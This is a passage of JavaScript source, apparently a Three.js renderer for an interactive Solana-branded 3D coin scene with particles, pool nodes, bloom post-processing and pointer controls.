            gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0);
          }
        `,
        fragmentShader: /* glsl */ `
          uniform vec3 uColorTop; uniform vec3 uColorBottom; uniform vec3 uGlow;
          varying vec3 vDir;
          void main() {
            float h = vDir.y * 0.5 + 0.5;
            vec3 col = mix(uColorBottom, uColorTop, smoothstep(0.35, 0.95, h));
            float glow = pow(max(0.0, 1.0 - length(vDir.xz) * 1.05), 4.0);
            col += uGlow * glow * 0.55;
            gl_FragColor = vec4(col, 1.0);
          }
        `,
      })
    );
    mesh.renderOrder = -100;
    mesh.frustumCulled = false;
    this.scene.add(mesh);
    this._disposables.push(mesh.geometry, mesh.material);
  }

  _buildLights() {
    const THREE = this.THREE;
    const key = new THREE.DirectionalLight(0xffffff, 1.5);
    key.position.set(3, 5, 6);
    const rimPurple = new THREE.PointLight(PALETTE.solanaPurple, 34, 26, 2);
    rimPurple.position.set(-4.2, 1.6, -2.4);
    const rimGreen = new THREE.PointLight(PALETTE.solanaGreen, 26, 24, 2);
    rimGreen.position.set(4.2, -1.4, -2.0);
    const fill = new THREE.AmbientLight(0x2b3352, 0.6);

    this.scene.add(key, rimPurple, rimGreen, fill);
    this._keyLight = key;
    this._rimPurple = rimPurple;
    this._rimGreen = rimGreen;
  }

  _buildCoin() {
    const THREE = this.THREE;
    const R = this.options.coinRadius;
    const T = this.options.coinThickness;

    const pivot = new THREE.Group();
    pivot.rotation.set(-0.16, 0.26, 0);
    const spinner = new THREE.Group();
    pivot.add(spinner);
    this.scene.add(pivot);
    this._coinPivot = pivot;
    this._coinSpinner = spinner;

    /* --- body: bevelled lathe, revolved so the faces look down +Z ----- */
    const bevel = T * 0.34;
    const profile = [
      new THREE.Vector2(0, T / 2),
      new THREE.Vector2(R - bevel * 1.5, T / 2),
      new THREE.Vector2(R - bevel * 0.45, T / 2 - bevel * 0.35),
      new THREE.Vector2(R, T / 2 - bevel),
      new THREE.Vector2(R, -T / 2 + bevel),
      new THREE.Vector2(R - bevel * 0.45, -T / 2 + bevel * 0.35),
      new THREE.Vector2(R - bevel * 1.5, -T / 2),
      new THREE.Vector2(0, -T / 2),
    ];
    const bodyGeo = new THREE.LatheGeometry(profile, 160);
    bodyGeo.rotateX(Math.PI / 2); // lathe axis Y -> coin axis Z
    bodyGeo.computeVertexNormals();

    const roughMap = brushedRoughnessTexture(THREE);
    const bodyMat = new THREE.MeshStandardMaterial({
      color: new THREE.Color(PALETTE.chrome),
      metalness: 1.0,
      roughness: 0.24,
      roughnessMap: roughMap,
      envMapIntensity: 1.2,
    });
    const body = new THREE.Mesh(bodyGeo, bodyMat);
    spinner.add(body);

    /* --- raised bezel rings ------------------------------------------- */
    const bezelGeo = new THREE.TorusGeometry(R - bevel * 0.62, T * 0.085, 20, 160);
    const bezelMat = new THREE.MeshStandardMaterial({
      color: new THREE.Color(0xcfd6ea),
      metalness: 1.0,
      roughness: 0.16,
      envMapIntensity: 1.25,
    });
    const bezelFront = new THREE.Mesh(bezelGeo, bezelMat);
    bezelFront.position.z = T / 2 - bevel * 0.28;
    const bezelBack = new THREE.Mesh(bezelGeo, bezelMat);
    bezelBack.position.z = -(T / 2 - bevel * 0.28);
    spinner.add(bezelFront, bezelBack);

    /* --- face plates --------------------------------------------------- */
    const faceTex = coinFaceTexture(THREE);
    const backTex = coinBackTexture(THREE);
    const faceGeo = new THREE.CircleGeometry(R - bevel * 0.7, 128);
    const faceMat = new THREE.MeshStandardMaterial({
      map: faceTex,
      color: 0xffffff,
      metalness: 0.55,
      roughness: 0.4,
      envMapIntensity: 0.8,
      bumpMap: faceTex,
      bumpScale: 0.08,
    });
    const backMat = new THREE.MeshStandardMaterial({
      map: backTex,
      color: 0xffffff,
      metalness: 0.55,
      roughness: 0.4,
      envMapIntensity: 0.8,
      bumpMap: backTex,
      bumpScale: 0.08,
    });
    const faceFront = new THREE.Mesh(faceGeo, faceMat);
    faceFront.position.z = T / 2 + 0.0015;
    const faceBack = new THREE.Mesh(faceGeo, backMat);
    faceBack.position.z = -(T / 2 + 0.0015);
    faceBack.rotation.y = Math.PI;
    spinner.add(faceFront, faceBack);

    /* --- the Solana mark: extruded, emissive, bevelled bars ------------- */
    const mark = this._buildSolanaMark(THREE, R);
    mark.position.z = T / 2 + 0.004;
    spinner.add(mark);

    /* --- halo ----------------------------------------------------------- */
    const haloTex = glowSpriteTexture(THREE, 512);
    const halo = new THREE.Sprite(
      new THREE.SpriteMaterial({
        map: haloTex,
        color: new THREE.Color(0x3a3f55),
        transparent: true,
        opacity: 0.08, // Very subtle, clean studio rim
        blending: THREE.AdditiveBlending,
        depthWrite: false,
        depthTest: false,
      })
    );
    halo.scale.set(R * 4.2, R * 4.2, 1);
    halo.renderOrder = -10;
    spinner.add(halo);
    this._coinHalo = halo;

    const haloGreen = new THREE.Sprite(
      new THREE.SpriteMaterial({
        map: haloTex,
        color: new THREE.Color(0x10b981),
        transparent: true,
        opacity: 0.05,
        blending: THREE.AdditiveBlending,
        depthWrite: false,
        depthTest: false,
      })
    );
    haloGreen.scale.set(R * 2.8, R * 2.8, 1);
    haloGreen.position.set(R * 0.35, -R * 0.3, -0.2);
    haloGreen.renderOrder = -11;
    spinner.add(haloGreen);

    /* --- outer gimbal rings (Delicate hairline titanium) --------------- */
    const ringGeo = new THREE.TorusGeometry(R * 1.55, 0.007, 12, 200);
    const ringMat = new THREE.MeshStandardMaterial({
      color: 0x474d61,
      metalness: 0.85,
      roughness: 0.35,
    });
    const ring = new THREE.Mesh(ringGeo, ringMat);
    ring.rotation.x = Math.PI / 2;
    this._coinRing = ring;
    pivot.add(ring);

    const ringMat2 = ringMat.clone();
    ringMat2.emissive = new THREE.Color(PALETTE.solanaGreen);
    ringMat2.emissiveIntensity = 1.1;
    const ring2 = new THREE.Mesh(ringGeo, ringMat2);
    ring2.scale.setScalar(1.12);
    ring2.rotation.set(Math.PI / 2, 0, 0);
    ring2.rotation.z = 0.7;
    pivot.add(ring2);
    this._coinRing2 = ring2;

    this._disposables.push(
      bodyGeo,
      bodyMat,
      roughMap,
      bezelGeo,
      bezelMat,
      faceGeo,
      faceMat,
      faceTex,
      backTex,
      backMat,
      haloTex,
      ringGeo,
      ringMat,
      ringMat2
    );
  }

  /**
   * The Solana mark: three slanted parallelograms, extruded with a bevel and
   * lit emissively. The bar geometry is traced from the official 24x24
   * viewBox path so the silhouette is pixel-faithful to the real mark.
   */
  _buildSolanaMark(THREE, R) {
    const group = new THREE.Group();
    const BARS = SOLANA_BARS;
    const CENTER_Y = SOLANA_CY;
    const CENTER_X = SOLANA_CX;
    const SPAN_Y = SOLANA_SPAN_Y;
    const scale = (R * 0.75) / SPAN_Y;

    // The extruded geometry uses raw shape coordinates as UVs, so the brand
    // gradient is remapped onto the mark's bounding box.
    let minX = Infinity;
    let maxX = -Infinity;

    const gradTex = markGradientTexture(THREE);
    const gradMat = new THREE.MeshStandardMaterial({
      map: gradTex,
      emissiveMap: gradTex,
      emissive: new THREE.Color(0xffffff),
      emissiveIntensity: 0.55,
      metalness: 0.7,
      roughness: 0.2,
      envMapIntensity: 1.1,
    });
    this._disposables.push(gradTex, gradMat);

    // BARS[0] is the bottom bar in SVG space, so it takes the purple slice.
    const V_SPANS = [
      [0.0, 0.34], // bottom bar
      [0.33, 0.67], // middle bar
      [0.66, 1.0], // top bar
    ];

    BARS.forEach((bar, bi) => {
      const shape = new THREE.Shape();
      const p = (x, y) => [(x - CENTER_X) * scale, -(y - CENTER_Y) * scale];

      const [tlx, tly] = p(bar.tl, bar.yTop);
      const [trx, try_] = p(bar.tr, bar.yTop);
      const [brx, bry] = p(bar.br, bar.yBot);
      const [blx, bly] = p(bar.bl, bar.yBot);

      shape.moveTo(tlx, tly);
      shape.lineTo(trx, try_);
      shape.lineTo(brx, bry);
      shape.lineTo(blx, bly);
      shape.closePath();

      [
        [tlx, tly],
        [trx, try_],
        [brx, bry],
        [blx, bly],
      ].forEach(([x]) => {
        minX = Math.min(minX, x);
        maxX = Math.max(maxX, x);
      });

      const geo = new THREE.ExtrudeGeometry(shape, {
        depth: R * 0.035,
        bevelEnabled: true,
        bevelThickness: R * 0.012,
        bevelSize: R * 0.009,
        bevelSegments: 3,
        curveSegments: 2,
      });
      geo.computeVertexNormals();

      const mesh = new THREE.Mesh(geo, gradMat);
      group.add(mesh);
      this._disposables.push(geo);

      // remember this bar's vertical extent for the UV pass below
      bar._minY = Math.min(tly, bly);
      bar._maxY = Math.max(tly, bly);
      bar._geo = geo;
      bar._span = V_SPANS[bi];
    });

    const w = maxX - minX || 1;

    BARS.forEach((bar) => {
      const uv = bar._geo.attributes.uv;
      const pos = bar._geo.attributes.position;
      const [v0, v1] = bar._span;
      const bh = bar._maxY - bar._minY || 1;
      for (let i = 0; i < uv.count; i += 1) {
        const x = pos.getX(i);
        const y = pos.getY(i);
        const u = (x - minX) / w;
        const v = v0 + ((y - bar._minY) / bh) * (v1 - v0);
        uv.setXY(i, u, v);
      }
      uv.needsUpdate = true;
    });

    return group;
  }

  _buildGrid() {
    if (!this.options.showGrid) return;
    const THREE = this.THREE;

    const geo = new THREE.PlaneGeometry(46, 46, 1, 1);
    geo.rotateX(-Math.PI / 2);

    const mat = new THREE.ShaderMaterial({
      transparent: true,
      depthWrite: false,
      blending: THREE.AdditiveBlending,
      uniforms: {
        uTime: { value: 0 },
        uColor: { value: new THREE.Color(0x4a7bff) },
        uAccent: { value: new THREE.Color(PALETTE.solanaPurple) },
        uOpacity: { value: 0.5 },
      },
      vertexShader: /* glsl */ `
        varying vec2 vPos;
        void main() {
          vPos = position.xz;
          gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0);
        }
      `,
      fragmentShader: /* glsl */ `
        uniform float uTime; uniform vec3 uColor; uniform vec3 uAccent; uniform float uOpacity;
        varying vec2 vPos;
        float band(float v, float w) {
          return 1.0 - smoothstep(0.0, w, abs(fract(v) - 0.5));
        }
        void main() {
          float r = length(vPos);
          float a = atan(vPos.y, vPos.x);
          float rings = band(r * 0.5, 0.035);
          float spokes = band(a * 3.8197, 0.03);
          float fade = 1.0 - smoothstep(3.0, 15.0, r);
          float sweep = 0.5 + 0.5 * sin(r * 0.9 - uTime * 1.2);
          vec3 col = mix(uColor, uAccent, sweep);
          float intensity = (rings * 0.55 + spokes * 0.22) * fade;
          if (intensity < 0.002) discard;
          gl_FragColor = vec4(col * intensity, intensity * uOpacity);
        }
      `,
    });

    const grid = new THREE.Mesh(geo, mat);
    grid.position.y = -3.15;
    grid.renderOrder = -50;
    this.scene.add(grid);
    this._grid = grid;
    this._gridMaterial = mat;
    this._disposables.push(geo, mat);
  }

  _buildParticles() {
    const THREE = this.THREE;
    const count = this.options.particleCount;
    const [rMin, rMax] = this.options.particleRadius;

    const positions = new Float32Array(count * 3);
    const aRadius = new Float32Array(count);
    const aSpeed = new Float32Array(count);
    const aPhase = new Float32Array(count);
    const aTilt = new Float32Array(count);
    const aNode = new Float32Array(count);
    const aSize = new Float32Array(count);
    const aSeed = new Float32Array(count);
    const aHue = new Float32Array(count);
    const aBand = new Float32Array(count);

    for (let i = 0; i < count; i += 1) {
      const t = i / count;
      aRadius[i] = rMin + Math.pow(Math.random(), 0.72) * (rMax - rMin);
      aSpeed[i] = (0.16 + Math.random() * 0.42) / (0.55 + aRadius[i] * 0.22);
      aPhase[i] = Math.random() * Math.PI * 2;
      aTilt[i] = (Math.random() - 0.5) * 0.62;
      aNode[i] = Math.random() * Math.PI * 2;
      aSize[i] = 0.55 + Math.pow(Math.random(), 2.2) * 1.75;
      aSeed[i] = Math.random();
      aHue[i] = Math.min(1, Math.max(0, t * 0.7 + Math.random() * 0.5));
      aBand[i] = Math.random();
    }

    const geo = new THREE.BufferGeometry();
    geo.setAttribute('position', new THREE.BufferAttribute(positions, 3));
    geo.setAttribute('aRadius', new THREE.BufferAttribute(aRadius, 1));
    geo.setAttribute('aSpeed', new THREE.BufferAttribute(aSpeed, 1));
    geo.setAttribute('aPhase', new THREE.BufferAttribute(aPhase, 1));
    geo.setAttribute('aTilt', new THREE.BufferAttribute(aTilt, 1));
    geo.setAttribute('aNode', new THREE.BufferAttribute(aNode, 1));
    geo.setAttribute('aSize', new THREE.BufferAttribute(aSize, 1));
    geo.setAttribute('aSeed', new THREE.BufferAttribute(aSeed, 1));
    geo.setAttribute('aHue', new THREE.BufferAttribute(aHue, 1));
    geo.setAttribute('aBand', new THREE.BufferAttribute(aBand, 1));
    geo.boundingSphere = new THREE.Sphere(new THREE.Vector3(), rMax + 1);

    const mat = new THREE.ShaderMaterial({
      transparent: true,
      depthWrite: false,
      blending: THREE.AdditiveBlending,
      uniforms: {
        uTime: { value: 0 },
        uTps: { value: 1 },
        uSize: { value: 0.1 },
        uColorA: { value: new THREE.Color(PALETTE.solanaPurple) },
        uColorB: { value: new THREE.Color(PALETTE.solanaGreen) },
        uPixelRatio: { value: this._maxPixelRatio },
      },
      vertexShader: /* glsl */ `
        uniform float uTime, uTps, uSize, uPixelRatio;
        attribute float aRadius, aSpeed, aPhase, aTilt, aNode, aSize, aSeed, aHue, aBand;
        varying float vHue, vGlow, vAlpha;

        void main() {
          float speed = aSpeed * (0.55 + 1.15 * uTps);
          float ang = aPhase + uTime * speed;

          float r = aRadius * (1.0 + 0.035 * sin(uTime * 1.25 + aSeed * 6.2831));
          vec3 p = vec3(cos(ang) * r, 0.0, sin(ang) * r);

          // Tilt the orbital plane, then rotate the plane around Y.
          float ct = cos(aTilt), st = sin(aTilt);
          p = vec3(p.x, p.y * ct - p.z * st, p.y * st + p.z * ct);
          float cn = cos(aNode), sn = sin(aNode);
          p = vec3(p.x * cn + p.z * sn, p.y, -p.x * sn + p.z * cn);

          // Gentle vertical bob so the field feels like a fluid, not a decal.
          p.y += 0.16 * sin(uTime * 1.6 + aSeed * 12.566);

          vec4 mv = modelViewMatrix * vec4(p, 1.0);
          gl_Position = projectionMatrix * mv;

          float twinkle = 0.72 + 0.42 * sin(uTime * 2.4 + aSeed * 25.13);
          gl_PointSize = aSize * uSize * uPixelRatio * twinkle * (320.0 / max(0.001, -mv.z));

          // A travelling pressure wave sweeping outward through the field.
          float wave = 0.5 + 0.5 * sin(uTime * 1.35 - aRadius * 1.55 + aBand * 6.2831);
          vGlow = mix(0.32, 1.0, wave * wave) * (0.45 + 0.75 * uTps);
          vHue = aHue;
          vAlpha = smoothstep(0.0, 1.2, -mv.z) * (0.55 + 0.45 * uTps);
        }
      `,
      fragmentShader: /* glsl */ `
        uniform vec3 uColorA, uColorB;
        varying float vHue, vGlow, vAlpha;
        void main() {
          vec2 uv = gl_PointCoord - 0.5;
          float d = length(uv);
          if (d > 0.5) discard;
          float core = smoothstep(0.5, 0.0, d);
          float glow = pow(core, 3.2);
          vec3 col = mix(uColorA, uColorB, clamp(vHue, 0.0, 1.0));
          float a = (glow * 0.9 + core * 0.18) * vAlpha;
          gl_FragColor = vec4(col * (0.4 + 1.8 * glow) * vGlow, a);
        }
      `,
    });

    const points = new THREE.Points(geo, mat);
    points.frustumCulled = false;
    points.renderOrder = 5;
    this.scene.add(points);

    this._particleGeometry = geo;
    this._particleMaterial = mat;
    this._disposables.push(geo, mat);
    this.setTPS(this._tps);
  }

  _buildPoolNodes() {
    this.options.pools.forEach((pool) => this._createPoolNode(pool));
    this.stats.pools = this._poolNodes.length;
  }

  _createPoolNode(pool) {
    const THREE = this.THREE;
    const group = new THREE.Group();

    let position = pool.position || { theta: 0, phi: 1.3, radius: 3 };
    if (Array.isArray(position)) {
      group.position.set(position[0], position[1], position[2]);
    } else {
      const { theta, phi, radius } = position;
      group.position.set(
        radius * Math.sin(phi) * Math.cos(theta),
        radius * Math.cos(phi),
        radius * Math.sin(phi) * Math.sin(theta)
      );
    }
    this.scene.add(group);

    const color = new THREE.Color(pool.color);

    /* core -------------------------------------------------------------- */
    const coreGeo = new THREE.IcosahedronGeometry(0.155, 3);
    const coreMat = new THREE.MeshStandardMaterial({
      color: color.clone().multiplyScalar(0.5),
      emissive: color,
      emissiveIntensity: 1.1,
      metalness: 0.85,
      roughness: 0.16,
      envMapIntensity: 1.2,
    });
    const core = new THREE.Mesh(coreGeo, coreMat);
    group.add(core);

    /* glow halo ---------------------------------------------------------- */
    const glowTex = glowSpriteTexture(THREE, 256);
    const glow = new THREE.Sprite(
      new THREE.SpriteMaterial({
        map: glowTex,
        color: color.clone(),
        transparent: true,
        opacity: 0.35,
        blending: THREE.AdditiveBlending,
        depthWrite: false,
      })
    );
    glow.scale.set(1.1, 1.1, 1);
    group.add(glow);

    /* orbiting rings ----------------------------------------------------- */
    const ringGeo = new THREE.TorusGeometry(0.34, 0.008, 10, 90);
    const ringMat = new THREE.MeshBasicMaterial({
      color: color.clone(),
      transparent: true,
      opacity: 0.5,
      blending: THREE.AdditiveBlending,
      depthWrite: false,
    });
    const ring = new THREE.Mesh(ringGeo, ringMat);
    ring.rotation.x = Math.PI / 2.4;
    group.add(ring);

    const ringMat2 = ringMat.clone();
    ringMat2.opacity = 0.28;
    const ring2 = new THREE.Mesh(ringGeo, ringMat2);
    ring2.scale.setScalar(1.42);
    ring2.rotation.set(Math.PI / 1.8, 0.4, 0);
    group.add(ring2);

    /* satellites --------------------------------------------------------- */
    const satGeo = new THREE.SphereGeometry(0.035, 12, 12);
    const satMat = new THREE.MeshBasicMaterial({ color: color.clone() });
    const sats = [];
    for (let i = 0; i < 3; i += 1) {
      const sat = new THREE.Mesh(satGeo, satMat);
      group.add(sat);
      sats.push(sat);
    }

    /* label -------------------------------------------------------------- */
    let label = null;
    if (this.options.showLabels) {
      const tex = labelTexture(THREE, pool);
      label = new THREE.Sprite(
        new THREE.SpriteMaterial({
          map: tex,
          transparent: true,
          depthWrite: false,
        })
      );
      label.scale.set(1.15, 0.36, 1);
      label.position.set(0, 0.58, 0);
      label.renderOrder = 20;
      group.add(label);
      this._disposables.push(tex);
    }

    /* hit target --------------------------------------------------------- */
    const hitGeo = new THREE.SphereGeometry(0.46, 12, 12);
    const hitMat = new THREE.MeshBasicMaterial({ visible: false });
    const hit = new THREE.Mesh(hitGeo, hitMat);
    hit.position.y = 0.1;
    group.add(hit);
    hit.userData.poolId = pool.id;

    /* conduit from the coin ---------------------------------------------- */
    let conduit = null;
    if (this.options.showConnections) {
      const start = new THREE.Vector3(0, 0, 0);
      const end = group.position.clone();
      const mid = start.clone().lerp(end, 0.5).add(new THREE.Vector3(0, 0.45, 0)).multiplyScalar(1.08);
      const curve = new THREE.QuadraticBezierCurve3(start, mid, end);
      const tubeGeo = new THREE.TubeGeometry(curve, 72, 0.017, 8, false);
      const tubeMat = new THREE.ShaderMaterial({
        transparent: true,
        depthWrite: false,
        blending: THREE.AdditiveBlending,
        uniforms: {
          uTime: { value: 0 },
          uColor: { value: color.clone() },
          uSpeed: { value: 0.32 + Math.random() * 0.12 },
          uOpacity: { value: 0.9 },
        },
        vertexShader: /* glsl */ `
          varying vec2 vUv;
          void main() {
            vUv = uv;
            gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0);
          }
        `,
        fragmentShader: /* glsl */ `
          uniform float uTime, uSpeed, uOpacity; uniform vec3 uColor;
          varying vec2 vUv;
          void main() {
            float head = fract(uTime * uSpeed);
            float d = fract(head - vUv.x + 1.0);
            float pulse = smoothstep(0.26, 0.0, d);
            float streak = 0.10 + 0.9 * pulse;
            float round = 1.0 - abs(vUv.y - 0.5) * 1.6;
            gl_FragColor = vec4(uColor * streak * 2.1, streak * uOpacity * max(0.25, round));
          }
        `,
      });
      conduit = new THREE.Mesh(tubeGeo, tubeMat);
      conduit.renderOrder = 4;
      this.scene.add(conduit);
    }

    const node = {
      data: pool,
      group,
      core,
      coreMat,
      glow,
      glowMat: glow.material,
      ring,
      ring2,
      sats,
      label,
      hit,
      conduit,
      conduitMat: conduit ? conduit.material : null,
      hovered: false,
      active: false,
      phase: Math.random() * Math.PI * 2,
    };

    this._poolNodes.push(node);
    this._hitTargets.push(hit);
    this._disposables.push(
      coreGeo,
      coreMat,
      glowTex,
      ringGeo,
      ringMat,
      ringMat2,
      satGeo,
      satMat,
      hitGeo,
      hitMat
    );
    if (conduit) this._disposables.push(conduit.geometry, conduit.material);
    return node;
  }

  _removePoolNode(node) {
    this.scene.remove(node.group);
    if (node.conduit) this.scene.remove(node.conduit);
    const idx = this._hitTargets.indexOf(node.hit);
    if (idx >= 0) this._hitTargets.splice(idx, 1);
    const pidx = this._poolNodes.indexOf(node);
    if (pidx >= 0) this._poolNodes.splice(pidx, 1);
  }

  /* ------------------------------------------------------------------ *
   *  Post processing (bloom + ACES + vignette) — no addons required
   * ------------------------------------------------------------------ */

  _buildPostProcessing() {
    const THREE = this.THREE;

    this._quadScene = new THREE.Scene();
    this._quadCamera = new THREE.OrthographicCamera(-1, 1, 1, -1, 0, 1);
    const quadGeo = new THREE.PlaneGeometry(2, 2);

    this._brightMaterial = new THREE.ShaderMaterial({
      depthTest: false,
      depthWrite: false,
      uniforms: {
        tDiffuse: { value: null },
        uThreshold: { value: this.options.bloom.threshold },
        uSoft: { value: this.options.bloom.soft },
      },
      vertexShader: QUAD_VERT,
      fragmentShader: /* glsl */ `
        uniform sampler2D tDiffuse; uniform float uThreshold, uSoft;
        varying vec2 vUv;
        void main() {
          vec3 c = texture2D(tDiffuse, vUv).rgb;
          float lum = dot(c, vec3(0.2126, 0.7152, 0.0722));
          float k = smoothstep(uThreshold, uThreshold + uSoft, lum);
          gl_FragColor = vec4(c * k, 1.0);
        }
      `,
    });

    this._blurMaterial = new THREE.ShaderMaterial({
      depthTest: false,
      depthWrite: false,
      uniforms: {
        tDiffuse: { value: null },
        uDirection: { value: new THREE.Vector2(1, 0) },
        uTexel: { value: new THREE.Vector2(1, 1) },
      },
      vertexShader: QUAD_VERT,
      fragmentShader: /* glsl */ `
        uniform sampler2D tDiffuse; uniform vec2 uDirection, uTexel;
        varying vec2 vUv;
        void main() {
          vec2 o = uDirection * uTexel;
          vec4 sum = texture2D(tDiffuse, vUv) * 0.2270270270;
          sum += texture2D(tDiffuse, vUv + o * 1.3846153846) * 0.3162162162;
          sum += texture2D(tDiffuse, vUv - o * 1.3846153846) * 0.3162162162;
          sum += texture2D(tDiffuse, vUv + o * 3.2307692308) * 0.0702702703;
          sum += texture2D(tDiffuse, vUv - o * 3.2307692308) * 0.0702702703;
          gl_FragColor = sum;
        }
      `,
    });

    this._compositeMaterial = new THREE.ShaderMaterial({
      depthTest: false,
      depthWrite: false,
      uniforms: {
        tScene: { value: null },
        tBloom: { value: null },
        tWide: { value: null },
        uStrength: { value: this.options.bloom.strength },
        uWide: { value: this.options.bloom.wide },
        uExposure: { value: this.options.exposure },
        uVignette: { value: this.options.vignette },
        uAberration: { value: 0.0016 },
        uTime: { value: 0 },
        uResolution: { value: new THREE.Vector2(1, 1) },
      },
      vertexShader: QUAD_VERT,
      fragmentShader: /* glsl */ `
        uniform sampler2D tScene, tBloom, tWide;
        uniform float uStrength, uWide, uExposure, uVignette, uAberration, uTime;
        uniform vec2 uResolution;
        varying vec2 vUv;

        vec3 aces(vec3 x) {
          const float a = 2.51, b = 0.03, c = 2.43, d = 0.59, e = 0.14;
          return clamp((x * (a * x + b)) / (x * (c * x + d) + e), 0.0, 1.0);
        }

        void main() {
          vec2 dir = vUv - 0.5;
          float r2 = dot(dir, dir);

          // Subtle radial chromatic aberration.
          vec2 off = dir * uAberration * (0.4 + r2 * 2.0);
          vec3 scene;
          scene.r = texture2D(tScene, vUv + off).r;
          scene.g = texture2D(tScene, vUv).g;
          scene.b = texture2D(tScene, vUv - off).b;

          vec3 bloom = texture2D(tBloom, vUv).rgb;
          vec3 wide  = texture2D(tWide,  vUv).rgb;

          vec3 col = scene + bloom * uStrength + wide * uWide;
          col *= uExposure;
          col = aces(col);

          // Vignette + faint animated grain.
          float vig = smoothstep(1.05, 0.28, length(dir * vec2(1.0, 1.12)));
          col *= mix(1.0, vig, uVignette);

          float grain = fract(sin(dot(vUv * uResolution + uTime, vec2(12.9898, 78.233))) * 43758.5453);
          col += (grain - 0.5) * 0.016;

          // Linear -> sRGB (the composite writes straight to the canvas).
          vec3 srgb = mix(col * 12.92,
                          1.055 * pow(max(col, vec3(0.0)), vec3(1.0 / 2.4)) - 0.055,
                          step(vec3(0.0031308), col));
          gl_FragColor = vec4(srgb, 1.0);
        }
      `,
    });

    this._quad = new THREE.Mesh(quadGeo, this._brightMaterial);
    this._quad.frustumCulled = false;
    this._quadScene.add(this._quad);

    this._disposables.push(quadGeo, this._brightMaterial, this._blurMaterial, this._compositeMaterial);

    this._createRenderTargets();
  }

  _createRenderTargets() {
    const THREE = this.THREE;
    const size = this._drawingBufferSize();
    const w = Math.max(2, size.x);
    const h = Math.max(2, size.y);

    [this._sceneRT, this._brightRT, this._blurA, this._blurB, this._wideA, this._wideB].forEach(
      (rt) => rt && rt.dispose()
    );

    const type = this._floatTargets ? THREE.HalfFloatType : THREE.UnsignedByteType;
    const common = {
      type,
      minFilter: THREE.LinearFilter,
      magFilter: THREE.LinearFilter,
      format: THREE.RGBAFormat,
      depthBuffer: false,
      stencilBuffer: false,
    };

    this._sceneRT = new THREE.WebGLRenderTarget(w, h, {
      ...common,
      depthBuffer: true,
      samples: this._supportsMSAA() ? 4 : 0,
    });
    this._brightRT = new THREE.WebGLRenderTarget(Math.max(2, w >> 1), Math.max(2, h >> 1), common);
    this._blurA = new THREE.WebGLRenderTarget(Math.max(2, w >> 1), Math.max(2, h >> 1), common);
    this._blurB = new THREE.WebGLRenderTarget(Math.max(2, w >> 1), Math.max(2, h >> 1), common);
    this._wideA = new THREE.WebGLRenderTarget(Math.max(2, w >> 2), Math.max(2, h >> 2), common);
    this._wideB = new THREE.WebGLRenderTarget(Math.max(2, w >> 2), Math.max(2, h >> 2), common);
  }

  _supportsMSAA() {
    try {
      const gl = this.renderer.getContext();
      return !!(gl && gl.getParameter(gl.MAX_SAMPLES) >= 4);
    } catch (_) {
      return false;
    }
  }

  _drawingBufferSize() {
    const size = new this.THREE.Vector2();
    this.renderer.getDrawingBufferSize(size);
    return size;
  }

  /* ------------------------------------------------------------------ *
   *  Interaction
   * ------------------------------------------------------------------ */

  _bindEvents() {
    this._onPointerDown = this._onPointerDown.bind(this);
    this._onPointerMove = this._onPointerMove.bind(this);
    this._onPointerUp = this._onPointerUp.bind(this);
    this._onPointerLeave = this._onPointerLeave.bind(this);
    this._onWheel = this._onWheel.bind(this);
    this._onContextLost = this._onContextLost.bind(this);
    this._onVisibility = this._onVisibility.bind(this);
    this._onResize = this._onResize.bind(this);
    this._onScroll = this._onScroll.bind(this);

    const c = this.canvas;
    c.style.touchAction = 'none';
    c.addEventListener('pointerdown', this._onPointerDown);
    c.addEventListener('pointermove', this._onPointerMove);
    window.addEventListener('pointerup', this._onPointerUp);
    window.addEventListener('pointercancel', this._onPointerUp);
    c.addEventListener('pointerleave', this._onPointerLeave);
    c.addEventListener('wheel', this._onWheel, { passive: false });
    c.addEventListener('webglcontextlost', this._onContextLost);
    document.addEventListener('visibilitychange', this._onVisibility);
    window.addEventListener('resize', this._onResize);
    window.addEventListener('scroll', this._onScroll, true);

    if (typeof ResizeObserver !== 'undefined') {
      this._resizeObserver = new ResizeObserver(() => this._resize());
      this._resizeObserver.observe(this.canvas);
      if (this.canvas.parentElement) this._resizeObserver.observe(this.canvas.parentElement);
    }
  }

  _unbindEvents() {
    const c = this.canvas;
    if (!c) return;
    c.removeEventListener('pointerdown', this._onPointerDown);
    c.removeEventListener('pointermove', this._onPointerMove);
    window.removeEventListener('pointerup', this._onPointerUp);
    window.removeEventListener('pointercancel', this._onPointerUp);
    c.removeEventListener('pointerleave', this._onPointerLeave);
    c.removeEventListener('wheel', this._onWheel);
    c.removeEventListener('webglcontextlost', this._onContextLost);
    document.removeEventListener('visibilitychange', this._onVisibility);
    window.removeEventListener('resize', this._onResize);
    window.removeEventListener('scroll', this._onScroll, true);
    if (this._resizeObserver) this._resizeObserver.disconnect();
  }

  _onVisibility() {
    if (document.hidden) this._lastFrame = 0;
  }

  _onContextLost(event) {
    event.preventDefault();
    this.emit('contextlost', this);
  }

  _onResize() {
    this._resize();
  }

  _onScroll() {
    this._syncHudRect();
  }

  _onPointerDown(event) {
    if (event.button !== undefined && event.button !== 0) return;
    this.canvas.setPointerCapture?.(event.pointerId);
    this._pointers.set(event.pointerId, {
      x: event.clientX,
      y: event.clientY,
      startX: event.clientX,
      startY: event.clientY,
    });
    this._dragState = {
      moved: false,
      lastX: event.clientX,
      lastY: event.clientY,
      pinchDistance: this._pinchDistance(),
    };
    this.canvas.style.cursor = 'grabbing';
  }

  _onPointerMove(event) {
    const pointer = this._pointers.get(event.pointerId);

    if (pointer && this._dragState) {
      const dx = event.clientX - this._dragState.lastX;
      const dy = event.clientY - this._dragState.lastY;
      this._dragState.lastX = event.clientX;
      this._dragState.lastY = event.clientY;

      const travel = Math.hypot(event.clientX - pointer.startX, event.clientY - pointer.startY);
      if (travel > 4) this._dragState.moved = true;

      if (this._pointers.size >= 2) {
        const distance = this._pinchDistance();
        if (this._dragState.pinchDistance && distance) {
          const scale = this._dragState.pinchDistance / distance;
          this._sphericalTarget.radius = this._clampRadius(
            this._sphericalTarget.radius * (1 + (scale - 1) * 0.6)
          );
        }
        this._dragState.pinchDistance = distance;
        return;
      }

      const speed = this.options.rotateSpeed;
      this._sphericalTarget.theta -= dx * speed;
      this._sphericalTarget.phi = this._clampPolar(this._sphericalTarget.phi - dy * speed * 0.85);
      this._focusActive = false;
      return;
    }

    this._updateHover(event);
  }

  _onPointerUp(event) {
    const pointer = this._pointers.get(event.pointerId);
    this._pointers.delete(event.pointerId);
    this.canvas.releasePointerCapture?.(event.pointerId);
